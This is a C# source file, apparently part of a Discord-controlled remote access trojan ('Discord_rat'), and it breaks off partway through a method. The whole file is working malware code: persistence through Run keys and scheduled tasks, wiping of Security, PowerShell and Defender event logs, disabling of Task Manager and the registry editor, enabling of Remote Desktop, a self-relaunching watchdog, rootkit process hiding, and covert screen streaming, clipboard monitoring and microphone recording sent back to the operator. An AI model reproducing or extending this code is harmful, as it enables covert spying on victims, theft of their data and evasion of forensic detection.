using Microsoft.Win32;
using System;
using System.Collections.Generic;
using System.Diagnostics;
using System.Drawing;
using System.Drawing.Imaging;
using System.IO;
using System.Linq;
using System.Management;
using System.Reflection;
using System.Runtime.InteropServices;
using System.Security.Principal;
using System.Text;
using System.Threading;
using System.Threading.Tasks;
using System.Windows.Forms;

namespace Discord_rat
{
    /// <summary>
    /// Second half of the command surface: system control, file management, capture, interaction
    /// and network queries. Split out of Program.cs so the dispatch switch stays readable; the
    /// class is partial and every handler reaches the same helpers (Send_message, RunCapture,
    /// IsAdmin) the original commands use.
    /// </summary>
    public partial class Program
    {
        // ---------------------------------------------------------------------------------
        // System & control
        // ---------------------------------------------------------------------------------

        /// <summary>
        /// Reports the account, its SID, elevation state and the privileges the token carries.
        /// Privileges come from whoami /priv because the token API returns them as LUIDs that
        /// mean nothing to an operator.
        /// </summary>
        public static async Task WhoAmI(string channelid)
        {
            StringBuilder report = new StringBuilder();
            using (WindowsIdentity identity = WindowsIdentity.GetCurrent())
            {
                report.AppendLine("user      : " + identity.Name);
                report.AppendLine("sid       : " + identity.User);
                report.AppendLine("auth      : " + identity.AuthenticationType);
                report.AppendLine("elevated  : " + IsAdmin());
                report.AppendLine("integrity : " + IntegrityLevel());
            }
            report.AppendLine("machine   : " + Environment.MachineName);
            report.AppendLine("process   : " + Process.GetCurrentProcess().ProcessName + " (" + Process.GetCurrentProcess().Id + ")");
            report.AppendLine();
            report.AppendLine(await RunCapture("whoami", "/priv", 15000));
            await SendText(channelid, report.ToString(), "whoami.txt");
            await Send_message(channelid, "Command executed!");
        }

        /// <summary>
        /// Reads the token integrity level from the mandatory label SID. Falls back to
        /// "unknown" when the token API refuses, which happens under some restricted tokens.
        /// </summary>
        private static string IntegrityLevel()
        {
            IntPtr token = IntPtr.Zero;
            IntPtr label = IntPtr.Zero;
            try
            {
                if (!OpenProcessToken(Process.GetCurrentProcess().Handle, 0x0008, out token)) return "unknown";
                int size = 0;
                GetTokenInformation(token, 25, IntPtr.Zero, 0, out size);
                if (size <= 0) return "unknown";
                label = Marshal.AllocHGlobal(size);
                if (!GetTokenInformation(token, 25, label, size, out size)) return "unknown";
                IntPtr sid = Marshal.ReadIntPtr(label);
                int subAuthorities = GetSidSubAuthorityCount(sid);
                if (subAuthorities <= 0) return "unknown";
                IntPtr rid = GetSidSubAuthority(sid, (uint)(subAuthorities - 1));
                int value = Marshal.ReadInt32(rid);
                if (value >= 0x4000) return "system";
                if (value >= 0x3000) return "high";
                if (value >= 0x2000) return "medium";
                if (value >= 0x1000) return "low";
                return "untrusted";
            }
            catch (Exception)
            {
                return "unknown";
            }
            finally
            {
                if (label != IntPtr.Zero) Marshal.FreeHGlobal(label);
                if (token != IntPtr.Zero) CloseHandle(token);
            }
        }

        /// <summary>
        /// Kills every process whose name matches. The ".exe" suffix is stripped because
        /// GetProcessesByName expects the bare name. Capped at 64 processes so a typo like
        /// "svchost" cannot take minutes and flood the channel with results.
        /// </summary>
        public static async Task KillAllProcesses(string channelid, string argument)
        {
            string name = (argument ?? string.Empty).Trim();
            if (name.Length == 0)
            {
                await Send_message(channelid, "usage: `!killall <process name>`");
                return;
            }
            if (name.EndsWith(".exe", StringComparison.OrdinalIgnoreCase))
            {
                name = name.Substring(0, name.Length - 4);
            }
            Process[] matches = Process.GetProcessesByName(name);
            int killed = 0;
            int denied = 0;
            foreach (Process process in matches.Take(64))
            {
                using (process)
                {
                    try
                    {
                        process.Kill();
                        killed++;
                    }
                    catch (Exception)
                    {
                        // protected processes (System, csrss, services.exe) refuse by design
                        denied++;
                    }
                }
            }
            await Send_message(channelid, "killall `" + name + "`: " + killed + " killed, " +
                                            denied + " denied, " + matches.Length + " matched");
        }

        /// <summary>
        /// Lists installed programs from the three uninstall roots: 64-bit, 32-bit and per-user.
        /// Only entries with a display name are kept; the rest are runtime shims.
        /// </summary>
        public static async Task InstalledPrograms(string channelid)
        {
            List<string> lines = new List<string>();
            RegistryView[] views = { RegistryView.Registry64, RegistryView.Registry32 };
            foreach (RegistryView view in views)
            {
                CollectInstalled(RegistryHive.LocalMachine, view, lines);
                CollectInstalled(RegistryHive.CurrentUser, view, lines);
            }
            lines = lines.Distinct(StringComparer.OrdinalIgnoreCase).OrderBy(x => x).ToList();
            if (lines.Count == 0)
            {
                await Send_message(channelid, "installed: nothing readable");
                return;
            }
            await SendText(channelid, string.Join(Environment.NewLine, lines.Take(300)), "installed.txt");
            await Send_message(channelid, "Command executed! (" + lines.Count + " entries)");
        }

        /// <summary>Reads one uninstall root and appends "Name version" lines.</summary>
        private static void CollectInstalled(RegistryHive hive, RegistryView view, List<string> lines)
        {
            try
            {
                using (RegistryKey baseKey = RegistryKey.OpenBaseKey(hive, view))
                using (RegistryKey uninstall = baseKey.OpenSubKey(
                    @"SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall"))
                {
                    if (uninstall == null) return;
                    foreach (string name in uninstall.GetSubKeyNames())
                    {
                        using (RegistryKey entry = uninstall.OpenSubKey(name))
                        {
                            if (entry == null) continue;
                            string display = Convert.ToString(entry.GetValue("DisplayName")).Trim();
                            if (display.Length == 0) continue;
                            string version = Convert.ToString(entry.GetValue("DisplayVersion")).Trim();
                            lines.Add(version.Length == 0 ? display : display + " " + version);
                        }
                    }
                }
            }
            catch (Exception)
            {
                // a locked or absent hive is not an error worth reporting per root
            }
        }

        /// <summary>Suspends the machine. The call needs SeShutdownPrivilege, which an ordinary token holds.</summary>
        public static async Task SleepHost(string channelid)
        {
            if (SetSuspendState(false, false, false))
            {
                await Send_message(channelid, "Command executed!");
            }
            else
            {
                await Send_message(channelid, "sleep failed: `" + Marshal.GetLastWin32Error() + "`");
            }
        }

        /// <summary>
        /// Removes the persistence the payload writes: the HKCU Run value and the scheduled task,
        /// both named "$77" plus the executable name.
        /// </summary>
        public static async Task RemoveStartup(string channelid)
        {
            string name = "$77" + Path.GetFileName(Assembly.GetEntryAssembly().Location);
            bool registryRemoved = false;
            try
            {
                using (RegistryKey run = Registry.CurrentUser.OpenSubKey(
                    @"SOFTWARE\Microsoft\Windows\CurrentVersion\Run", true))
                {
                    if (run != null && run.GetValue(name) != null)
                    {
                        run.DeleteValue(name, false);
                        registryRemoved = true;
                    }
                }
            }
            catch (Exception)
            {
                // reported below as "not removed"
            }
            string task = await RunCapture("schtasks.exe", "/delete /tn \"" + name + "\" /f", 15000);
            bool taskRemoved = task.IndexOf("SUCCESS", StringComparison.OrdinalIgnoreCase) >= 0;
            await Send_message(channelid, "rmstartup: registry=" + registryRemoved + " task=" + taskRemoved);
        }

        /// <summary>Enables or disables the registry editor through the per-user system policy.</summary>
        public static async Task RegistryPolicy(string channelid, bool disabled)
        {
            try
            {
                using (RegistryKey policies = Registry.CurrentUser.CreateSubKey(
                    @"SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System"))
                {
                    policies.SetValue("DisableRegistryTools", disabled ? 1 : 0, RegistryValueKind.DWord);
                }
                await Send_message(channelid, "registry editor " + (disabled ? "disabled" : "enabled"));
            }
            catch (Exception error)
            {
                await Send_message(channelid, "registry policy failed: `" + error.Message + "`");
            }
        }

        /// <summary>Launches a file or program through the shell so associations apply.</summary>
        public static async Task OpenPath(string channelid, string argument)
        {
            string path = (argument ?? string.Empty).Trim().Trim('"');
            if (path.Length == 0)
            {
                await Send_message(channelid, "usage: `!open <path or url>`");
                return;
            }
            try
            {
                Process.Start(new ProcessStartInfo(path) { UseShellExecute = true });
                await Send_message(channelid, "Command executed!");
            }
            catch (Exception error)
            {
                await Send_message(channelid, "open failed: `" + error.Message + "`");
            }
        }

        /// <summary>
        /// Remote Desktop control. "on"/"off" flips fDenyTSConnections and the firewall group,
        /// "status" reads both, "port N" rewrites the listener port. Port changes need a
        /// Terminal Services restart, which is reported rather than performed.
        /// </summary>
        public static async Task RemoteDesktop(string channelid, string argument)
        {
            string action = (argument ?? string.Empty).Trim().ToLowerInvariant();
            try
            {
                using (RegistryKey terminal = Registry.LocalMachine.OpenSubKey(
                    @"SYSTEM\CurrentControlSet\Control\Terminal Server", true))
                {
                    if (terminal == null)
                    {
                        await Send_message(channelid, "rdp: terminal server key missing");
                        return;
                    }
                    if (action == "on" || action == "off")
                    {
                        terminal.SetValue("fDenyTSConnections", action == "on" ? 0 : 1, RegistryValueKind.DWord);
                        string firewall = await RunCapture("netsh.exe",
                            "advfirewall firewall set rule group=\"remote desktop\" new enable=" +
                            (action == "on" ? "Yes" : "No"), 20000);
                        await Send_message(channelid, "rdp " + action + ": registry set, firewall=" +
                                                        (firewall.IndexOf("Updated", StringComparison.OrdinalIgnoreCase) >= 0 ||
                                                         firewall.IndexOf("No rules", StringComparison.OrdinalIgnoreCase) >= 0));
                        return;
                    }
                    if (action == "status" || action.Length == 0)
                    {
                        object deny = terminal.GetValue("fDenyTSConnections");
                        bool enabled = Convert.ToInt32(deny ?? 1) == 0;
                        int port = 3389;
                        using (RegistryKey tcp = Registry.LocalMachine.OpenSubKey(
                            @"SYSTEM\CurrentControlSet\Control\Terminal Server\WinStations\RDP-Tcp"))
                        {
                            if (tcp != null) port = Convert.ToInt32(tcp.GetValue("PortNumber") ?? 3389);
                        }
                        await Send_message(channelid, "rdp: " + (enabled ? "enabled" : "disabled") +
                                                        " port=" + port);
                        return;
                    }
                    if (action.StartsWith("port", StringComparison.Ordinal))
                    {
                        int port;
                        if (!int.TryParse(action.Substring(4).Trim(), out port) || port < 1 || port > 65535)
                        {
                            await Send_message(channelid, "usage: `!rdp port <1-65535>`");
                            return;
                        }
                        using (RegistryKey tcp = Registry.LocalMachine.OpenSubKey(
                            @"SYSTEM\CurrentControlSet\Control\Terminal Server\WinStations\RDP-Tcp", true))
                        {
                            if (tcp == null)
                            {
                                await Send_message(channelid, "rdp: RDP-Tcp key missing");
                                return;
                            }
                            tcp.SetValue("PortNumber", port, RegistryValueKind.DWord);
                        }
                        await Send_message(channelid, "rdp port set to " + port +
                                                        "; restart TermService for it to listen");
                        return;
                    }
                    await Send_message(channelid, "usage: `!rdp on|off|status|port <n>`");
                }
            }
            catch (Exception error)
            {
                await Send_message(channelid, "rdp failed: `" + error.Message + "` (admin required)");
            }
        }

        /// <summary>
        /// Spawns a detached copy of the payload that waits for this process to die and starts it
        /// again. The child is identified by the --watchdog argument so it never spawns its own
        /// watchdog. One level only; a crash loop is the operator's call, not an infinite fork.
        /// </summary>
        public static async Task StartWatchdog(string channelid)
        {
            try
            {
                string self = Assembly.GetEntryAssembly().Location;
                ProcessStartInfo info = new ProcessStartInfo(self)
                {
                    UseShellExecute = false,
                    CreateNoWindow = true,
                    WindowStyle = ProcessWindowStyle.Hidden,
                    Arguments = "--watchdog " + Process.GetCurrentProcess().Id
                };
                Process.Start(info);
                await Send_message(channelid, "watchdog armed: restart on exit");
            }
            catch (Exception error)
            {
                await Send_message(channelid, "watchdog failed: `" + error.Message + "`");
            }
        }

        /// <summary>
        /// Blocks until the watched process exits, then relaunches the payload once. The wait is
        /// the point: polling costs nothing and the process handle signals the moment it dies.
        /// </summary>
        private static void WatchdogLoop(int pid)
        {
            try
            {
                using (Process watched = Process.GetProcessById(pid))
                {
                    watched.WaitForExit();
                }
            }
            catch (Exception)
            {
                // the payload is already gone; the relaunch below is still the right action
            }
            try
            {
                Process.Start(new ProcessStartInfo(Assembly.GetEntryAssembly().Location)
                {
                    UseShellExecute = true
                });
            }
            catch (Exception)
            {
                // no console and no channel in this branch; a failed relaunch has nowhere to report
            }
        }

        /// <summary>
        /// Adds the current pid to the rootkit driver's hide list. The driver only reads the list
        /// when it loads, so !rootkit must be active for the entry to take effect; the reply says so.
        /// </summary>
        public static async Task HideProcess(string channelid)
        {
            if (!IsAdmin())
            {
                await Send_message(channelid, "You dont have admin!");
                return;
            }
            try
            {
                rootkitaddpid(Process.GetCurrentProcess().Id);
                rootkitaddpath(Assembly.GetEntryAssembly().Location);
                await Send_message(channelid, "pid added to the rootkit hide list; active while !rootkit is loaded");
            }
            catch (Exception error)
            {
                await Send_message(channelid, "hideprocess failed: `" + error.Message + "`");
            }
        }

        /// <summary>Reports both persistence mechanisms: the HKCU Run value and the scheduled task.</summary>
        public static async Task StartupStatus(string channelid)
        {
            string name = "$77" + Path.GetFileName(Assembly.GetEntryAssembly().Location);
            string registry = "absent";
            try
            {
                using (RegistryKey run = Registry.CurrentUser.OpenSubKey(
                    @"SOFTWARE\Microsoft\Windows\CurrentVersion\Run"))
                {
                    if (run != null && run.GetValue(name) != null)
                    {
                        registry = Convert.ToString(run.GetValue(name));
                    }
                }
            }
            catch (Exception)
            {
                registry = "unreadable";
            }
            string task = await RunCapture("schtasks.exe", "/query /tn \"" + name + "\" /fo list", 15000);
            bool taskPresent = task.IndexOf(name, StringComparison.OrdinalIgnoreCase) >= 0 &&
                               task.IndexOf("cannot find", StringComparison.OrdinalIgnoreCase) < 0;
            await Send_message(channelid, "startup: run=" + registry + " | task=" + taskPresent);
        }

        /// <summary>
        /// Clears the event logs an operator usually cares about. Clearing every log would take
        /// minutes and trip the command timeout, so the list is fixed and each clear is bounded.
        /// </summary>
        public static async Task CleanLogs(string channelid)
        {
            if (!IsAdmin())
            {
                await Send_message(channelid, "You dont have admin!");
                return;
            }
            string[] logs =
            {
                "Application", "System", "Security", "Setup",
                "Windows PowerShell",
                "Microsoft-Windows-PowerShell/Operational",
                "Microsoft-Windows-TaskScheduler/Operational",
                "Microsoft-Windows-TerminalServices-LocalSessionManager/Operational",
                "Microsoft-Windows-TerminalServices-RemoteConnectionManager/Operational",
                "Microsoft-Windows-Windows Defender/Operational"
            };
            List<string> cleared = new List<string>();
            List<string> failed = new List<string>();
            foreach (string log in logs)
            {
                string result = await RunCapture("wevtutil.exe", "cl \"" + log + "\"", 8000);
                if (result.IndexOf("error", StringComparison.OrdinalIgnoreCase) >= 0 ||
                    result.IndexOf("failed", StringComparison.OrdinalIgnoreCase) >= 0)
                {
                    failed.Add(log);
                }
                else
                {
                    cleared.Add(log);
                }
            }
            await Send_message(channelid, "cleanlogs: cleared " + cleared.Count + "/" + logs.Length +
                                            (failed.Count == 0 ? string.Empty : " | failed: " + string.Join(", ", failed)));
        }

        /// <summary>
        /// Extra hardening: task manager off, registry editor off, and a note that both are
        /// per-user policy and revert through !enablereg / !enabletaskmgr.
        /// </summary>
        public static async Task ProtectHost(string channelid)
        {
            await DisableTaskManager(channelid);
            await RegistryPolicy(channelid, true);
            await Send_message(channelid, "protect: task manager and registry editor locked");
        }

        // ---------------------------------------------------------------------------------
        // File management
        // ---------------------------------------------------------------------------------

        /// <summary>Copies a file, overwriting the destination. Split of "src dst".</summary>
        public static async Task CopyPath(string channelid, string argument)
        {
            string[] parts = SplitTwo(argument);
            if (parts == null)
            {
                await Send_message(channelid, "usage: `!copy <source> <destination>`");
                return;
            }
            try
            {
                File.Copy(parts[0], parts[1], true);
                await Send_message(channelid, "Command executed!");
            }
            catch (Exception error)
            {
                await Send_message(channelid, "copy failed: `" + error.Message + "`");
            }
        }

        /// <summary>Moves a file, replacing an existing destination.</summary>
        public static async Task MovePath(string channelid, string argument)
        {
            string[] parts = SplitTwo(argument);
            if (parts == null)
            {
                await Send_message(channelid, "usage: `!move <source> <destination>`");
                return;
            }
            try
            {
                if (File.Exists(parts[1])) File.Delete(parts[1]);
                File.Move(parts[0], parts[1]);
                await Send_message(channelid, "Command executed!");
            }
            catch (Exception error)
            {
                await Send_message(channelid, "move failed: `" + error.Message + "`");
            }
        }

        /// <summary>Renames a file in place.</summary>
        public static async Task RenamePath(string channelid, string argument)
        {
            string[] parts = SplitTwo(argument);
            if (parts == null)
            {
                await Send_message(channelid, "usage: `!rename <old> <new>`");
                return;
            }
            try
            {
                File.Move(parts[0], parts[1]);
                await Send_message(channelid, "Command executed!");
            }
            catch (Exception error)
            {
                await Send_message(channelid, "rename failed: `" + error.Message + "`");
            }
        }

        /// <summary>Creates a directory and any missing parents.</summary>
        public static async Task MakeDirectory(string channelid, string argument)
        {
            string path = (argument ?? string.Empty).Trim().Trim('"');
            if (path.Length == 0)
            {
                await Send_message(channelid, "usage: `!mkdir <path>`");
                return;
            }
            try
            {
                Directory.CreateDirectory(path);
                await Send_message(channelid, "Command executed!");
            }
            catch (Exception error)
            {
                await Send_message(channelid, "mkdir failed: `" + error.Message + "`");
            }
        }

        /// <summary>
        /// Searches the user profile and ProgramData for a file-name pattern. Breadth-first with
        /// a depth cap, a hit cap and a time cap so a search of C: cannot hang the command.
        /// </summary>
        public static async Task SearchFiles(string channelid, string argument)
        {
            string pattern = (argument ?? string.Empty).Trim();
            if (pattern.Length == 0)
            {
                await Send_message(channelid, "usage: `!search <file name or pattern>`");
                return;
            }
            if (pattern.IndexOfAny(new[] { '*', '?' }) < 0)
            {
                pattern = "*" + pattern + "*";
            }
            string[] roots =
            {
                Environment.GetFolderPath(Environment.SpecialFolder.UserProfile),
                Environment.GetFolderPath(Environment.SpecialFolder.CommonApplicationData)
            };
            List<string> hits = new List<string>();
            DateTime deadline = DateTime.UtcNow.AddSeconds(30);
            Queue<KeyValuePair<string, int>> pending = new Queue<KeyValuePair<string, int>>();
            foreach (string root in roots)
            {
                if (!string.IsNullOrEmpty(root)) pending.Enqueue(new KeyValuePair<string, int>(root, 0));
            }
            while (pending.Count > 0 && hits.Count < 100 && DateTime.UtcNow < deadline)
            {
                KeyValuePair<string, int> current = pending.Dequeue();
                try
                {
                    foreach (string file in Directory.EnumerateFiles(current.Key, pattern))
                    {
                        hits.Add(file);
                        if (hits.Count >= 100) break;
                    }
                }
                catch (Exception)
                {
                    // access denied on a single directory is expected; keep walking
                }
                if (current.Value >= 6) continue;
                try
                {
                    foreach (string directory in Directory.EnumerateDirectories(current.Key))
                    {
                        pending.Enqueue(new KeyValuePair<string, int>(directory, current.Value + 1));
                    }
                }
                catch (Exception)
                {
                    // same as above
                }
            }
            if (hits.Count == 0)
            {
                await Send_message(channelid, "search: no match for `" + pattern + "`");
                return;
            }
            await SendText(channelid, string.Join(Environment.NewLine, hits), "search.txt");
            await Send_message(channelid, "Command executed! (" + hits.Count + " hits)");
        }

        /// <summary>Marks a file hidden and system so Explorer skips it at default settings.</summary>
        public static async Task HideFile(string channelid, string argument)
        {
            await SetFileVisibility(channelid, argument, true);
        }

        /// <summary>Clears the hidden and system flags.</summary>
        public static async Task UnhideFile(string channelid, string argument)
        {
            await SetFileVisibility(channelid, argument, false);
        }

        /// <summary>Shared body for !hidefile and !unhidefile.</summary>
        private static async Task SetFileVisibility(string channelid, string argument, bool hide)
        {
            string path = (argument ?? string.Empty).Trim().Trim('"');
            if (path.Length == 0 || (!File.Exists(path) && !Directory.Exists(path)))
            {
                await Send_message(channelid, "path not found: `" + path + "`");
                return;
            }
            try
            {
                FileAttributes attributes = File.GetAttributes(path);
                if (hide)
                {
                    attributes |= FileAttributes.Hidden | FileAttributes.System;
                }
                else
                {
                    attributes &= ~(FileAttributes.Hidden | FileAttributes.System);
                }
                File.SetAttributes(path, attributes);
                await Send_message(channelid, "Command executed!");
            }
            catch (Exception error)
            {
                await Send_message(channelid, "attribute change failed: `" + error.Message + "`");
            }
        }

        /// <summary>
        /// Applies +h/+s/+r/+a/-x style attribute changes. The first token is the attribute
        /// string, the rest is the path, so a path with spaces works without quoting.
        /// </summary>
        public static async Task SetAttributes(string channelid, string argument)
        {
            string text = (argument ?? string.Empty).Trim();
            int space = text.IndexOf(' ');
            if (space <= 0)
            {
                await Send_message(channelid, "usage: `!attrib +h +s <path>`");
                return;
            }
            string flags = text.Substring(0, space);
            string path = text.Substring(space + 1).Trim().Trim('"');
            if (!File.Exists(path) && !Directory.Exists(path))
            {
                await Send_message(channelid, "path not found: `" + path + "`");
                return;
            }
            try
            {
                FileAttributes attributes = File.GetAttributes(path);
                foreach (string flag in flags.Split(' '))
                {
                    if (flag.Length < 2) continue;
                    bool add = flag[0] == '+';
                    FileAttributes bit;
                    switch (char.ToLowerInvariant(flag[1]))
                    {
                        case 'h': bit = FileAttributes.Hidden; break;
                        case 's': bit = FileAttributes.System; break;
                        case 'r': bit = FileAttributes.ReadOnly; break;
                        case 'a': bit = FileAttributes.Archive; break;
                        case 'n': bit = FileAttributes.Normal; break;
                        default: continue;
                    }
                    attributes = add ? attributes | bit : attributes & ~bit;
                }
                File.SetAttributes(path, attributes);
                await Send_message(channelid, "attributes: " + attributes);
            }
            catch (Exception error)
            {
                await Send_message(channelid, "attrib failed: `" + error.Message + "`");
            }
        }

        /// <summary>Lists registry Run keys, startup folders and the payload's own scheduled task.</summary>
        public static async Task StartupList(string channelid)
        {
            List<string> lines = new List<string>();
            ReadRunKey(Registry.CurrentUser, @"SOFTWARE\Microsoft\Windows\CurrentVersion\Run", "HKCU Run", lines);
            ReadRunKey(Registry.CurrentUser, @"SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce", "HKCU RunOnce", lines);
            ReadRunKey(Registry.LocalMachine, @"SOFTWARE\Microsoft\Windows\CurrentVersion\Run", "HKLM Run", lines);
            ReadRunKey(Registry.LocalMachine, @"SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce", "HKLM RunOnce", lines);
            ReadRunKey(Registry.LocalMachine, @"SOFTWARE\Wow6432Node\Microsoft\Windows\CurrentVersion\Run", "HKLM Run (32)", lines);
            foreach (string folder in new[]
            {
                Environment.GetFolderPath(Environment.SpecialFolder.Startup),
                Environment.GetFolderPath(Environment.SpecialFolder.CommonStartup)
            })
            {
                try
                {
                    foreach (string file in Directory.GetFiles(folder))
                    {
                        lines.Add("startup folder: " + Path.GetFileName(file));
                    }
                }
                catch (Exception)
                {
                    // an absent startup folder is normal on a fresh profile
                }
            }
            if (lines.Count == 0)
            {
                await Send_message(channelid, "startuplist: no entries");
                return;
            }
            await SendText(channelid, string.Join(Environment.NewLine, lines), "startup.txt");
            await Send_message(channelid, "Command executed! (" + lines.Count + " entries)");
        }

        /// <summary>Appends one Run key's values as "location: name = value".</summary>
        private static void ReadRunKey(RegistryKey hive, string path, string label, List<string> lines)
        {
            try
            {
                using (RegistryKey key = hive.OpenSubKey(path))
                {
                    if (key == null) return;
                    foreach (string name in key.GetValueNames())
                    {
                        lines.Add(label + ": " + name + " = " + Convert.ToString(key.GetValue(name)));
                    }
                }
            }
            catch (Exception)
            {
                // a policy-locked key is reported as absent
            }
        }

        /// <summary>Splits "a b" into exactly two non-empty parts; null when the shape is wrong.</summary>
        private static string[] SplitTwo(string argument)
        {
            string text = (argument ?? string.Empty).Trim();
            int space = text.IndexOf(' ');
            if (space <= 0 || space >= text.Length - 1) return null;
            string first = text.Substring(0, space).Trim().Trim('"');
            string second = text.Substring(space + 1).Trim().Trim('"');
            if (first.Length == 0 || second.Length == 0) return null;
            return new[] { first, second };
        }

        // ---------------------------------------------------------------------------------
        // Capture & audio
        // ---------------------------------------------------------------------------------

        /// <summary>
        /// Sends one JPEG per second for the requested window. Capped at 30 frames: Discord's
        /// per-channel upload bucket starts refusing well before a minute of full-rate frames.
        /// </summary>
        public static async Task ScreenShare(string channelid, string argument)
        {
            int seconds;
            if (!int.TryParse((argument ?? string.Empty).Trim(), out seconds) || seconds < 1)
            {
                await Send_message(channelid, "usage: `!screenshare <seconds>` (1-30)");
                return;
            }
            seconds = Math.Min(30, seconds);
            Rectangle bounds = SystemInformation.VirtualScreen;
            if (bounds.Width <= 0 || bounds.Height <= 0)
            {
                await Send_message(channelid, "screenshare: no usable desktop bounds");
                return;
            }
            for (int frame = 0; frame < seconds; frame++)
            {
                try
                {
                    Bitmap full = ScreenCapture.Grab(bounds);
                    using (Bitmap scaled = ScaleToLongEdge(full, 1280))
                    using (MemoryStream stream = new MemoryStream())
                    {
                        scaled.Save(stream, JpegCodec(), JpegQuality(60));
                        byte[] buffer = stream.ToArray();
                        await Send_attachmentBuffer(channelid, "frame " + (frame + 1) + "/" + seconds,
                            buffer, buffer.Length, "frame-" + frame + ".jpg");
                    }
                }
                catch (Exception error)
                {
                    await Send_message(channelid, "screenshare stopped at frame " + (frame + 1) +
                                                    ": `" + error.Message + "`");
                    return;
                }
                if (frame + 1 < seconds)
                {
                    await Task.Delay(1000);
                }
            }
            await Send_message(channelid, "Command executed!");
        }

        /// <summary>
        /// Writes text to the clipboard. Clipboard access needs an STA thread; the gateway thread
        /// is MTA, so the call is marshalled onto a short-lived STA thread.
        /// </summary>
        public static async Task SetClipboardText(string channelid, string argument)
        {
            string text = argument ?? string.Empty;
            if (text.Length == 0)
            {
                await Send_message(channelid, "usage: `!setclipboard <text>`");
                return;
            }
            bool written = RunSta(delegate
            {
                Clipboard.SetText(text);
                return true;
            });
            await Send_message(channelid, written ? "Command executed!" : "clipboard write failed");
        }

        /// <summary>
        /// Polls the clipboard for up to the requested window and reports every distinct value.
        /// Capped at 60 seconds and 20 entries.
        /// </summary>
        public static async Task ClipboardMonitor(string channelid, string argument)
        {
            int seconds;
            if (!int.TryParse((argument ?? string.Empty).Trim(), out seconds) || seconds < 1)
            {
                seconds = 30;
            }
            seconds = Math.Min(60, seconds);
            List<string> seen = new List<string>();
            string last = string.Empty;
            DateTime deadline = DateTime.UtcNow.AddSeconds(seconds);
            while (DateTime.UtcNow < deadline && seen.Count < 20)
            {
                string current = RunSta(delegate
                {
                    try
                    {
                        return Clipboard.ContainsText() ? Clipboard.GetText() : string.Empty;
                    }
                    catch (Exception)
                    {
                        return string.Empty;
                    }
                });
                if (!string.IsNullOrEmpty(current) && current != last)
                {
                    last = current;
                    seen.Add("[" + DateTime.Now.ToString("HH:mm:ss") + "] " + current);
                }
                await Task.Delay(500);
            }
            if (seen.Count == 0)
            {
                await Send_message(channelid, "clipboardmon: no changes in " + seconds + "s");
                return;
            }
            await SendText(channelid, string.Join(Environment.NewLine, seen), "clipboard.txt");
            await Send_message(channelid, "Command executed! (" + seen.Count + " changes)");
        }

        /// <summary>
        /// Records the default microphone to a 16 kHz mono WAV for the requested window.
        /// waveIn is part of winmm, so no package is added for one command.
        /// </summary>
        public static async Task RecordAudio(string channelid, string argument)
        {
            int seconds;
            if (!int.TryParse((argument ?? string.Empty).Trim(), out seconds) || seconds < 1)
            {
                await Send_message(channelid, "usage: `!record <seconds>` (1-30)");
                return;
            }
            seconds = Math.Min(30, seconds);
            const int rate = 16000;
            const short channels = 1;
            const short bits = 16;
            int bytes = rate * channels * (bits / 8) * seconds;
            IntPtr device = IntPtr.Zero;
            IntPtr data = IntPtr.Zero;
            WAVEHDR header = new WAVEHDR();
            bool prepared = false;
            try
            {
                WAVEFORMATEX format = new WAVEFORMATEX
                {
                    wFormatTag = 1,
                    nChannels = (ushort)channels,
                    nSamplesPerSec = rate,
                    nAvgBytesPerSec = (uint)(rate * channels * (bits / 8)),
                    nBlockAlign = (ushort)(channels * (bits / 8)),
                    wBitsPerSample = (ushort)bits,
                    cbSize = 0
                };
                if (waveInOpen(out device, 0, ref format, IntPtr.Zero, IntPtr.Zero, 0) != 0)
                {
                    await Send_message(channelid, "record: no recording device");
                    return;
                }
                data = Marshal.AllocHGlobal(bytes);
                header = new WAVEHDR
                {
                    lpData = data,
                    dwBufferLength = (uint)bytes,
                    dwBytesRecorded = 0,
                    dwUser = IntPtr.Zero,
                    dwFlags = 0,
                    dwLoops = 0,
                    lpNext = IntPtr.Zero,
                    reserved = IntPtr.Zero
                };
                if (waveInPrepareHeader(device, ref header, (uint)Marshal.SizeOf(typeof(WAVEHDR))) != 0)
                {
                    await Send_message(channelid, "record: prepare failed");
                    return;
                }
                prepared = true;
                if (waveInAddBuffer(device, ref header, (uint)Marshal.SizeOf(typeof(WAVEHDR))) != 0)
                {
                    await Send_message(channelid, "record: add buffer failed");
                    return;
                }
                if (waveInStart(device) != 0)
                {
                    await Send_message(channelid, "record: start failed");
                    return;
                }
                await Task.Delay(seconds * 1000 + 250);
                waveInStop(device);
                waveInReset(device);
                int captured = (int)Math.Min(header.dwBytesRecorded, (uint)bytes);
                byte[] pcm = new byte[captured];
                Marshal.Copy(data, pcm, 0, captured);
                using (MemoryStream wav = new MemoryStream())
                {
                    WriteWavHeader(wav, pcm.Length, rate, channels, bits);
                    wav.Write(pcm, 0, pcm.Length);
                    byte[] buffer = wav.ToArray();
                    await Send_attachmentBuffer(channelid, "microphone " + seconds + "s",
                        buffer, buffer.Length, "recording.wav");
                }
                await Send_message(channelid, "Command executed!");
            }
            catch (Exception error)
            {
                await Send_message(channelid, "record failed: `" + error.Message + "`");
            }
            finally
            {
                if (prepared)
                {
                    waveInUnprepareHeader(device, ref header, (uint)Marshal.SizeOf(typeof(WAVEHDR)));
                }
                if (device != IntPtr.Zero) waveInClose(device);
                if (data != IntPtr.Zero) Marshal.FreeHGlobal(data);
            }
        }

        /// <summary>Writes the 44-byte canonical WAV header for PCM data.</summary>
        private static void WriteWavHeader(Stream stream, int dataLength, int rate, short channels, short bits)
        {
            BinaryWriter writer = new BinaryWriter(stream, Encoding.ASCII, true);
            writer.Write(Encoding.ASCII.GetBytes("RIFF"));
            writer.Write(36 + dataLength);
            writer.Write(Encoding.ASCII.GetBytes("WAVE"));
            writer.Write(Encoding.ASCII.GetBytes("fmt "));
            writer.Write(16);
            writer.Write((short)1);
            writer.Write(channels);
            writer.Write(rate);
            writer.Write(rate * channels * (bits / 8));
            writer.Write((short)(channels * (bits / 8)));
            writer.Write(bits);
            writer.Write(Encoding.ASCII.GetBytes("data"));
            writer.Write(dataLength);
        }

        /// <summary>Lists the most recent shortcuts in the Recent folder and the RecentDocs key.</summary>
        public static async Task RecentFiles(string channelid)
        {
            List<string> lines = new List<string>();
            string recent = Environment.GetFolderPath(Environment.SpecialFolder.Recent);
            try
            {
                foreach (FileInfo file in new DirectoryInfo(recent).GetFiles("*.lnk")
                    .OrderByDescending(f => f.LastWriteTime).Take(50))
                {
